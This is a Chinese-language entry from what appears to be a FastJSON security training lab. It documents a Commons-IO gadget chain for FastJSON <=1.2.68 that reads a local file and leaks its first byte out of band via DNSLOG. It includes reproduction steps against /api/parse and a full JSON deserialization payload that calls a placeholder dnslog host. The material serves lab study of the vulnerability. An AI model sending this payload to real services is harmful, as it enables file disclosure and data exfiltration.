---
id: v168-readfile-dns
title: Commons-IO 读文件 — DNSLOG 外带（仅首字节验证）
category: FastJSON <=1.2.68 文件读写
navLabel: 读文件(DNSLOG)
navOrder: 17
learnOrder: 31
difficulty: 入门
affected: 原始场景
scenario: v168-readfile-dns
businessEndpoint: /api/parse
businessField: prefs
summary: 当前靶场实测该链只能稳定验证首字节/单字节 OOB，多字节前缀会在 ByteOrderMark 构造阶段失败，不支持完整文件读取。标签保留用于查看 payload 和限制说明，自动 DNSLOG 探测工具暂时隐藏。
source: 1.0.0
versions: <=1.2.68
---

# Commons-IO 读文件 — DNSLOG 外带（仅首字节验证）

## 概述
当前靶场实测该链只能稳定验证首字节/单字节 OOB，多字节前缀会在 ByteOrderMark 构造阶段失败，不支持完整文件读取。标签保留用于查看 payload 和限制说明，自动 DNSLOG 探测工具暂时隐藏。

## 场景信息
- 限制：仅首字节/单字节验证
- 不支持：完整文件读取
- 依赖：commons-io

## 复现步骤
1. 阅读上方原理与场景信息；
2. 在右侧业务场景或专家模式（/api/parse）发送下方 Payload；
3. 观察验证面板（业务响应 / 产物 / beacon / 命令输出）。

## Payload（原始场景）
```json
{
  "abc":{"@type":"java.lang.AutoCloseable","@type":"org.apache.commons.io.input.BOMInputStream","delegate":{"@type":"org.apache.commons.io.input.ReaderInputStream","reader":{"@type":"jdk.nashorn.api.scripting.URLReader","url":"file:///<LEGACY_PROJECT_ROOT>/poc-temp/read/v168-read-proof.txt"},"charsetName":"UTF-8","bufferSize":1024},"boms":[{"@type":"org.apache.commons.io.ByteOrderMark","charsetName":"UTF-8","bytes":[114,111,111,116]}]},
  "address":{"@type":"java.lang.AutoCloseable","@type":"org.apache.commons.io.input.BOMInputStream","delegate":{"@type":"org.apache.commons.io.input.ReaderInputStream","reader":{"@type":"jdk.nashorn.api.scripting.URLReader","url":"http://YOUR.dnslog.cn"},"charsetName":"UTF-8","bufferSize":1024},"boms":[{"$ref":"$.abc.BOM[0]"}]},
  "xxx":{"$ref":"$.address.BOM[0]"}
}
```

## 说明
本篇由 1.0.0 原项目场景「Commons-IO 读文件 — DNSLOG 外带（仅首字节验证）」全量导入，保证知识条目完整；详细链级跟踪可在后续版本继续深化。

## 来源
- FastJSON 靶场 1.0.0 场景：`v168-readfile-dns`
- 默认端点：`/api/parse`
